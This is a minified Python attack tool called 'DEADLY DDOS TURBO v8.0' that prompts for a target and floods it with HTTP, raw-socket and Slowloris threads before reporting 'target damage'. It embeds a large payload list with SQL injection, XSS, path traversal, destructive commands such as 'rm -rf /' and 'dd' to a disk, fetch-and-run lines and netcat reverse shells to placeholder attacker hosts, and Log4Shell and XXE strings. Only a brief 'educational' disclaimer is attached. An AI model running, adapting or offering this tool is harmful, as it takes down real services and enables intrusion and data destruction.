g='abcdefghijklmnopqrstuvwxyz'
c='start_time'
b=int
V=''
U=input
T=range
R=Exception
O='rps'
N='failed'
M=True
J=False
I='successful'
F='total_requests'
B=print
import os,sys,time as D,random as E,requests as S,threading as Y,socket as L,ssl
from datetime import datetime
from colorama import init,Fore as C,Back as G,Style as H
import urllib3 as K
from concurrent.futures import ThreadPoolExecutor
import hashlib
from urllib.parse import urlparse as n
K.disable_warnings(K.exceptions.InsecureRequestWarning)
init(autoreset=M)
class P:RED=C.LIGHTRED_EX;GREEN=C.LIGHTGREEN_EX;YELLOW=C.LIGHTYELLOW_EX;BLUE=C.LIGHTBLUE_EX;MAGENTA=C.LIGHTMAGENTA_EX;CYAN=C.LIGHTCYAN_EX;WHITE=C.LIGHTWHITE_EX;BLACK=C.BLACK;BG_RED=G.LIGHTRED_EX;BG_GREEN=G.LIGHTGREEN_EX;BG_YELLOW=G.LIGHTYELLOW_EX;BG_BLUE=G.LIGHTBLUE_EX;BG_MAGENTA=G.LIGHTMAGENTA_EX;BG_CYAN=G.LIGHTCYAN_EX;BG_WHITE=G.LIGHTWHITE_EX;BG_BLACK=G.BLACK;BRIGHT=H.BRIGHT;DIM=H.DIM;RESET=H.RESET_ALL
A=P
class Q:
	def __init__(A):A.stats={F:0,I:0,N:0,c:0,O:0};A.is_attacking=J;A.threads=[];A.virus_user_agents=['Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)','Mozilla/5.0 (compatible; Bingbot/2.0; +http://www.bing.com/bingbot.htm)','FacebookExternalHit/1.1 (+http://www.facebook.com/externalhit_uatext.php)','Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/536.6 (KHTML, like Gecko) Chrome/20.0.1092.0 Safari/536.6','Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 5.1; Trident/4.0; .NET CLR 1.1.4322; .NET CLR 2.0.50727; .NET CLR 3.0.4506.2152; .NET CLR 3.5.30729)','Mozilla/5.0 (Windows; U; Windows NT 5.1; en-US) AppleWebKit/531.21.8 (KHTML, like Gecko) Version/4.0.4 Safari/531.21.10','Mozilla/5.0 (Windows; U; Windows NT 6.1; en-US) AppleWebKit/533.19.4 (KHTML, like Gecko) Version/5.0.2 Safari/533.18.5','sqlmap/1.4.8#stable (http://sqlmap.org)','nikto/2.1.6','Mozilla/5.0 (X11; Linux x86_64; rv:78.0) Gecko/20100101 Firefox/78.0','Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)','Mozilla/5.0 (compatible; MJ12bot/v1.4.8; http://mj12bot.com/)','Mozilla/5.0 (compatible; DotBot/1.2; +https://opensiteexplorer.org/dotbot)','Metasploit RSPEC','Nessus Vulnerability Scanner','OpenVAS XML Parser','Acunetix Web Vulnerability Scanner','Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/98.0.4758.102 Safari/537.36 EvilBot/1.0','Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.4692.99 Safari/537.36 HackTool/1.0'];A.malicious_payloads=["' OR '1'='1' -- -","' UNION SELECT NULL,username,password FROM users-- -","'; DROP DATABASE mysql; --","' OR 1=1; EXEC master..xp_cmdshell('format C:'); --","' AND 1=0 UNION SELECT 1,@@version,3,4,5-- -","' OR SLEEP(10)-- -","' OR BENCHMARK(10000000,MD5('test'))-- -","' OR 1=1; SHUTDOWN; --","<script>while(1){alert('DESTROYED')}</script>",'<img src=x onerror=\'document.body.innerHTML="<h1>HACKED</h1>"\'>',"<body onload='setInterval(function(){window.open()},100)'>",'<iframe src=javascript:alert(document.cookie)>','<svg onload=alert(1)>','<math><mi//onclick=alert(1)>CLICK','<marquee loop=1 width=0 onfinish=alert(1)>','../../../../../../../../etc/passwd','....//....//....//....//etc/shadow','..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd','..%252f..%252f..%252f..%252fetc%252fpasswd','..%c0%af..%c0%af..%c0%af..%c0%afetc%c0%afpasswd','..\\..\\..\\..\\..\\windows\\system32\\config\\SAM','C:\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts','; rm -rf /','| wget http://evil.com/malware.sh -O /tmp/m && chmod +x /tmp/m && /tmp/m','` curl http://malicious.com/exploit.py | python3 `','$(nc -e /bin/sh attacker.com 4444)',"'; system('cat /etc/passwd'); '",'| format C: /y','&& del /F /Q C:\\Windows\\System32\\*','%s'*100000,'%n'*50000,'A'*1000000,'\x90'*1000+'1ÀPh//shh/bin\x89ãPS\x89á°\x0bÍ\x80','\\x41'*5000,'file:///etc/passwd','gopher://127.0.0.1:25/xHELO%20localhost','http://0.0.0.0:0/','ldap://evil.com:389/cn=exploit','dict://attacker.com:1337/exploit','victim@example.com\nBCC: hacker@evil.com','admin@example.com\r\nSubject: PWNED','test@test.com%0ACc:attacker@evil.com','sessionid=../../../etc/passwd','user=admin; path=/../../../tmp','token=<script>alert(1)</script>','username='+'A'*10000,'password='+'B'*50000,'data='+'C'*100000,'json='+'{'+','.join([f'"{A}":"{"x"*1000}"'for A in T(1000)])+'}','| cat /etc/passwd','; ls -la /','` whoami `','$(id)','| net user','; ipconfig /all','test.php.jpg','shell.php%00.jpg','.htaccess','web.config',"' OR 1=1; UPDATE users SET password='hacked'; --","'; TRUNCATE TABLE logs; --","' OR 1=1; DROP TABLE customers; --",'${jndi:ldap://evil.com:1389/Exploit}','#{7*7}','*{7*7}','@{7*7}','<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>','<?xml version="1.0"?><!DOCTYPE data [<!ENTITY a0 "dos"><!ENTITY a1 "&a0;&a0;"><!ENTITY a2 "&a1;&a1;">]><data>&a2;</data>','%3Cscript%3Ealert%281%29%3C%2Fscript%3E','&#x3C;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3E;&#x61;&#x6C;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;&#x3C;&#x2F;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3E;','/.%2e/%2e%2e/%2e%2e/etc/passwd','/\\../\\../\\../etc/passwd','/..;/..;/..;/etc/passwd',"'; system('format C: /q /y'); --",'| dd if=/dev/zero of=/dev/sda','` mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc evil.com 1337 > /tmp/f `']
	def clear_screen(A):os.system('cls'if os.name=='nt'else'clear')
	def show_header(C):C.clear_screen();D=f"""
{A.BG_RED}{A.BLACK}╔══════════════════════════════════════════════════════════════════════════════════╗
║{A.BG_RED}{A.WHITE}  ██████╗ ███████╗ █████╗ ██╗     {A.BG_BLACK}{A.RED} ██████╗ ██████╗  ██████╗ ███████╗{A.BG_RED}{A.WHITE}  ║
║{A.BG_RED}{A.WHITE}  ██╔══██╗██╔════╝██╔══██╗██║     {A.BG_BLACK}{A.RED} ██╔══██╗██╔══██╗██╔═══██╗██╔════╝{A.BG_RED}{A.WHITE}  ║
║{A.BG_RED}{A.WHITE}  ██║  ██║█████╗  ███████║██║     {A.BG_BLACK}{A.RED} ██║  ██║██████╔╝██║   ██║███████╗{A.BG_RED}{A.WHITE}  ║
║{A.BG_RED}{A.WHITE}  ██║  ██║██╔══╝  ██╔══██║██║     {A.BG_BLACK}{A.RED} ██║  ██║██╔══██╗██║   ██║╚════██║{A.BG_RED}{A.WHITE}  ║
║{A.BG_RED}{A.WHITE}  ██████╔╝███████╗██║  ██║███████╗{A.BG_BLACK}{A.RED} ██████╔╝██║  ██║╚██████╔╝███████║{A.BG_RED}{A.WHITE}  ║
║{A.BG_RED}{A.WHITE}  ╚═════╝ ╚══════╝╚═╝  ╚═╝╚══════╝{A.BG_BLACK}{A.RED} ╚═════╝ ╚═╝  ╚═╝ ╚═════╝ ╚══════╝{A.BG_RED}{A.WHITE}  ║
╠══════════════════════════════════════════════════════════════════════════════════╣
║ {A.BG_WHITE}{A.RED}🔥 TURBO DDOS v8.0 - SERVER DESTROYER MODE {A.BG_RED}{A.WHITE}                          ║
║ {A.BG_WHITE}{A.RED}⚡ THREADS: 500-1000 | RANGE: MAXIMUM | ANTI-GAGAL TECHNOLOGY {A.BG_RED}{A.WHITE}       ║
╚══════════════════════════════════════════════════════════════════════════════════╝{A.RESET}
""";B(D)
	def animated_loading(J,text,duration=2):
		C=duration;G=['🔥','💀','⚡','🔴','🟠','🟡','🟢','🔵','🟣'];E=D.time()
		while D.time()-E<C:
			for H in G:
				F=b((D.time()-E)/C*100);I='█'*(F//2)+'░'*(50-F//2);B(f"\r{A.YELLOW}[{H}] {text} {A.CYAN}[{I}] {A.GREEN}{F}%{A.RESET}",end=V);D.sleep(.1)
				if D.time()-E>=C:break
		B(f"\r{A.GREEN}[✓] {text} {A.BRIGHT}COMPLETED!{A.RESET}")
	def get_random_headers(B):A='no-cache';return{'User-Agent':E.choice(B.virus_user_agents),'Accept':'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8','Accept-Language':'en-US,en;q=0.5','Accept-Encoding':'gzip, deflate, br','Connection':'keep-alive','Upgrade-Insecure-Requests':'1','Cache-Control':A,'Pragma':A,'X-Forwarded-For':f"{E.randint(1,255)}.{E.randint(1,255)}.{E.randint(1,255)}.{E.randint(1,255)}",'X-Real-IP':f"{E.randint(1,255)}.{E.randint(1,255)}.{E.randint(1,255)}.{E.randint(1,255)}",'Referer':'https://www.google.com/search?q='+V.join(E.choices(g,k=10))}
	def turbo_ddos_attack(C):
		f='Unknown';e='http://';a='https://';C.show_header();B(f"{A.BG_RED}{A.WHITE}💀 TURBO DDOS ATTACK - SERVER DESTROYER MODE{A.RESET}");B(f"{A.BLUE}══════════════════════════════════════════════════════════════════════════════════{A.RESET}");G=U(f"{A.CYAN}[?] Masukkan target URL/IP: {A.WHITE}").strip()
		if not G.startswith((e,a)):G=e+G
		try:o=n(G);P=o.netloc;Q=L.gethostbyname(P);B(f"{A.GREEN}[+] Resolved: {P} -> {Q}{A.RESET}")
		except R as d:B(f"{A.RED}[!] DNS Resolution failed: {d}{A.RESET}");Q=f;P=G
		H=120;Z=500;p=1000;B(f"\n{A.BG_RED}{A.WHITE}⚡ TURBO CONFIGURATION:{A.RESET}");B(f"{A.YELLOW}🎯 Target: {A.WHITE}{G}{A.RESET}");B(f"{A.YELLOW}🌐 IP: {A.WHITE}{Q}{A.RESET}");B(f"{A.YELLOW}⏱️  Duration: {A.WHITE}{H} seconds{A.RESET}");B(f"{A.YELLOW}🧵 Threads: {A.WHITE}{Z} - {p} (Auto-Scaling){A.RESET}");B(f"{A.YELLOW}🔥 Mode: {A.WHITE}TURBO MAXIMUM DESTRUCTION{A.RESET}");C.stats={F:0,I:0,N:0,c:D.time(),O:0};C.is_attacking=M
		def q():
			A=S.Session();L=S.adapters.HTTPAdapter(pool_connections=100,pool_maxsize=100);A.mount(e,L);A.mount(a,L);M=D.time()+H
			while D.time()<M and C.is_attacking:
				try:
					B=E.randint(1,4)
					if B==1:O=E.choice(C.malicious_payloads);K=A.get(f"{G}?q={O}&cache={E.randint(10000,99999)}",headers=C.get_random_headers(),timeout=3,verify=J)
					elif B==2:P='x'*E.randint(1000,5000);K=A.post(G,data={'data':P,'exploit':E.choice(C.malicious_payloads)},headers=C.get_random_headers(),timeout=3,verify=J)
					elif B==3:K=A.head(G,headers=C.get_random_headers(),timeout=3,verify=J)
					else:Q=V.join(E.choices(g,k=10));K=A.get(f"{G}/{Q}",headers=C.get_random_headers(),timeout=3,verify=J)
					C.stats[F]+=1;C.stats[I]+=1
				except R:C.stats[F]+=1;C.stats[N]+=1
		def r():
			J=D.time()+H
			while D.time()<J and C.is_attacking:
				try:B=L.socket(L.AF_INET,L.SOCK_STREAM);B.settimeout(2);K=443 if G.startswith(a)else 80;B.connect((Q if Q!=f else P,K));A=f"GET /{E.choice(C.malicious_payloads)} HTTP/1.1\r\n";A+=f"Host: {P}\r\n";A+=f"User-Agent: {E.choice(C.virus_user_agents)}\r\n";A+='Connection: keep-alive\r\n'*10;A+='\r\n';B.send(A.encode());D.sleep(.5);B.close();C.stats[I]+=1;C.stats[F]+=1
				except R:C.stats[N]+=1;C.stats[F]+=1
		def s():
			J=D.time()+H
			while D.time()<J and C.is_attacking:
				try:
					A=L.socket(L.AF_INET,L.SOCK_STREAM);A.settimeout(4);K=443 if G.startswith(a)else 80;A.connect((Q if Q!=f else P,K));B=f"POST /{E.randint(1000,9999)} HTTP/1.1\r\n";B+=f"Host: {P}\r\n";B+='Content-Length: 1000000\r\n';B+=f"User-Agent: {E.choice(C.virus_user_agents)}\r\n";A.send(B.encode());M=D.time()
					while D.time()-M<30 and D.time()<J and C.is_attacking:A.send(f"X-{E.randint(1000,9999)}: {E.randint(1000,9999)}\r\n".encode());D.sleep(E.uniform(1,3))
					A.close();C.stats[I]+=1;C.stats[F]+=1
				except R:C.stats[N]+=1;C.stats[F]+=1
		def t():
			E=C.stats[c];J=0;K=E
			while D.time()<E+H+5 and C.is_attacking:
				G=D.time();P=G-E
				if G-K>=1:L=C.stats[F];C.stats[O]=L-J;J=L;K=G
				M=C.stats[I]/C.stats[F]*100 if C.stats[F]>0 else 0;N=max(0,b(E+H-G));B(f"\r{A.RED}💀 ATTACKING {A.WHITE}| {A.GREEN}Req: {C.stats[F]} {A.WHITE}| {A.CYAN}RPS: {C.stats[O]} {A.WHITE}| {A.YELLOW}Success: {M:.1f}% {A.WHITE}| {A.MAGENTA}Time: {N}s {A.RESET}",end=V);D.sleep(.5)
		B(f"\n{A.BG_RED}{A.WHITE}🚀 STARTING TURBO DDOS ATTACK...{A.RESET}");C.threads=[];h=Z*4//10;C.animated_loading(f"Launching {h} HTTP Flood threads",2)
		for W in T(h):K=Y.Thread(target=q,daemon=M);C.threads.append(K);K.start()
		i=Z*4//10;C.animated_loading(f"Launching {i} Socket Attack threads",2)
		for W in T(i):K=Y.Thread(target=r,daemon=M);C.threads.append(K);K.start()
		j=Z*2//10;C.animated_loading(f"Launching {j} Slowloris threads",2)
		for W in T(j):K=Y.Thread(target=s,daemon=M);C.threads.append(K);K.start()
		u=Y.Thread(target=t,daemon=M);u.start();B(f"\n\n{A.BG_RED}{A.WHITE}🔥 TURBO ATTACK RUNNING - MAXIMUM DESTRUCTION IN PROGRESS...{A.RESET}")
		for W in T(H,0,-1):
			if not C.is_attacking:break
			v=H-W;k=50;l=b(k*v/H);w='█'*l+'░'*(k-l);x='⚡'*min(5,C.stats[O]//200);B(f"\r{A.RED}⏰ {A.WHITE}Time: {W:3d}s {A.YELLOW}[{w}] {A.CYAN}{x} {A.GREEN}RPS: {C.stats[O]}{A.RESET}",end=V);D.sleep(1)
		C.is_attacking=J;B(f"\n\n{A.BG_GREEN}{A.WHITE}✅ TURBO ATTACK COMPLETED!{A.RESET}");C.animated_loading('Analyzing target damage',3)
		try:
			y=D.time();m=S.get(G,timeout=10,verify=J);X=D.time()-y
			if m.status_code==200:
				if X>8:B(f"{A.BG_RED}{A.WHITE}💀 TARGET SEVERELY DAMAGED! Response time: {X:.2f}s{A.RESET}")
				elif X>4:B(f"{A.BG_YELLOW}{A.BLACK}⚠️  TARGET WEAKENED! Response time: {X:.2f}s{A.RESET}")
				else:B(f"{A.BG_BLUE}{A.WHITE}ℹ️  TARGET STILL RESPONDING! Response time: {X:.2f}s{A.RESET}")
			else:B(f"{A.BG_RED}{A.WHITE}🎯 TARGET MAY BE DOWN! Status: {m.status_code}{A.RESET}")
		except S.exceptions.Timeout:B(f"{A.BG_RED}{A.WHITE}💀 TARGET TIMEOUT - COMPLETE DESTRUCTION ACHIEVED!{A.RESET}")
		except S.exceptions.ConnectionError:B(f"{A.BG_RED}{A.WHITE}💀 TARGET CONNECTION REFUSED - SERVER CRASHED!{A.RESET}")
		except R as d:B(f"{A.BG_YELLOW}{A.BLACK}⚠️  Target check error: {d}{A.RESET}")
		B(f"\n{A.BG_BLUE}{A.WHITE}📊 TURBO ATTACK FINAL STATISTICS:{A.RESET}");B(f"{A.CYAN}🎯 Total Requests: {A.WHITE}{C.stats[F]:,}{A.RESET}");B(f"{A.GREEN}✅ Successful: {A.WHITE}{C.stats[I]:,}{A.RESET}");B(f"{A.RED}❌ Failed: {A.WHITE}{C.stats[N]:,}{A.RESET}")
		if C.stats[F]>0:z=C.stats[I]/C.stats[F]*100;A0=C.stats[F]/H;B(f"{A.MAGENTA}📈 Success Rate: {A.WHITE}{z:.1f}%{A.RESET}");B(f"{A.YELLOW}⚡ Average RPS: {A.WHITE}{A0:.1f}{A.RESET}");B(f"{A.CYAN}🔥 Peak RPS: {A.WHITE}{C.stats[O]}{A.RESET}")
		U(f"\n{A.CYAN}[+] Press Enter to return to main menu...{A.RESET}")
	def port_scanner(C):C.show_header();B(f"{A.BG_RED}{A.WHITE}🔍 ADVANCED PORT SCANNER - VULNERABILITY DETECTOR{A.RESET}")
	def vulnerability_scanner(C):C.show_header();B(f"{A.BG_RED}{A.WHITE}🛡️  WEBSITE VULNERABILITY SCANNER - SECURITY AUDIT{A.RESET}")
	def system_info(C):C.show_header();B(f"{A.BG_RED}{A.WHITE}💻 SYSTEM INFORMATION - ATTACK STATISTICS{A.RESET}");B(f"\n{A.CYAN}System Information:{A.RESET}");B(f"{A.YELLOW}OS: {A.WHITE}{os.name}{A.RESET}");B(f"{A.YELLOW}Python Version: {A.WHITE}{sys.version}{A.RESET}");B(f"\n{A.CYAN}Attack Statistics:{A.RESET}");B(f"{A.YELLOW}Total Requests: {A.WHITE}{C.stats[F]}{A.RESET}");B(f"{A.YELLOW}Successful: {A.WHITE}{C.stats[I]}{A.RESET}");B(f"{A.YELLOW}Failed: {A.WHITE}{C.stats[N]}{A.RESET}");U(f"\n{A.CYAN}[+] Press Enter to continue...{A.RESET}")
	def main_menu(C):
		while M:
			C.show_header();B(f"{A.CYAN}🎯 DEADLY DDOS TURBO v8.0 - MAIN MENU:{A.RESET}");B(f"{A.BLUE}══════════════════════════════════════════════════════════════════════════════════{A.RESET}");B(f"{A.RED}[1] {A.BRIGHT}TURBO DDOS ATTACK{A.RESET} {A.YELLOW}(500-1000 Threads, Maximum Destruction){A.RESET}");B(f"{A.RED}[2] {A.BRIGHT}ADVANCED PORT SCANNER{A.RESET} {A.YELLOW}(Vulnerability Detection){A.RESET}");B(f"{A.RED}[3] {A.BRIGHT}WEBSITE VULNERABILITY SCANNER{A.RESET} {A.YELLOW}(Security Audit){A.RESET}");B(f"{A.RED}[4] {A.BRIGHT}SYSTEM INFORMATION{A.RESET} {A.YELLOW}(Attack Statistics){A.RESET}");B(f"{A.RED}[5] {A.BRIGHT}EXIT TURBO SYSTEM{A.RESET}");B(f"{A.BLUE}══════════════════════════════════════════════════════════════════════════════════{A.RESET}");B(f"{A.MAGENTA}💡 Features: {A.WHITE}Virus User-Agents ⚡ Turbo Speed 💀 Anti-Gagal Technology{A.RESET}");E=U(f"\n{A.CYAN}[?] Select option [{A.GREEN}1-5{A.CYAN}]: {A.WHITE}").strip()
			if E=='1':C.turbo_ddos_attack()
			elif E=='2':C.port_scanner()
			elif E=='3':C.vulnerability_scanner()
			elif E=='4':C.system_info()
			elif E=='5':B(f"\n{A.BG_RED}{A.WHITE}💀 Shutting down Turbo DDoS System...{A.RESET}");C.is_attacking=J;C.animated_loading('Cleaning attack traces',2);B(f"{A.BG_GREEN}{A.WHITE}✅ System securely terminated!{A.RESET}");break
			else:B(f"\n{A.BG_RED}{A.WHITE}❌ Invalid selection!{A.RESET}");D.sleep(1)
def W():
	try:
		import requests;from bs4 import BeautifulSoup;B(f"{A.BG_GREEN}{A.WHITE}[✓] Turbo DDoS System Initialized!{A.RESET}");D.sleep(1);B(f"\n{A.BG_RED}{A.WHITE}🚫 LEGAL DISCLAIMER:{A.RESET}");B(f"{A.BG_YELLOW}{A.BLACK}⚠️  FOR EDUCATIONAL AND AUTHORIZED TESTING ONLY!{A.RESET}");B(f"{A.BG_RED}{A.WHITE}🔒 UNAUTHORIZED USE IS ILLEGAL!{A.RESET}");E=U(f"\n{A.CYAN}[?] Accept responsibility? (y/N): {A.WHITE}").lower()
		if E=='y':F=Q();F.main_menu()
		else:B(f"\n{A.BG_YELLOW}{A.BLACK}[!] Access denied. Exiting...{A.RESET}")
	except ImportError as C:B(f"{A.BG_RED}{A.WHITE}[!] Missing dependency: {C}{A.RESET}");B(f"{A.BG_YELLOW}{A.BLACK}[!] Run: pip install requests beautifulsoup4 colorama{A.RESET}")
	except R as C:B(f"{A.BG_RED}{A.WHITE}[!] System error: {C}{A.RESET}")
if __name__=='__main__':W()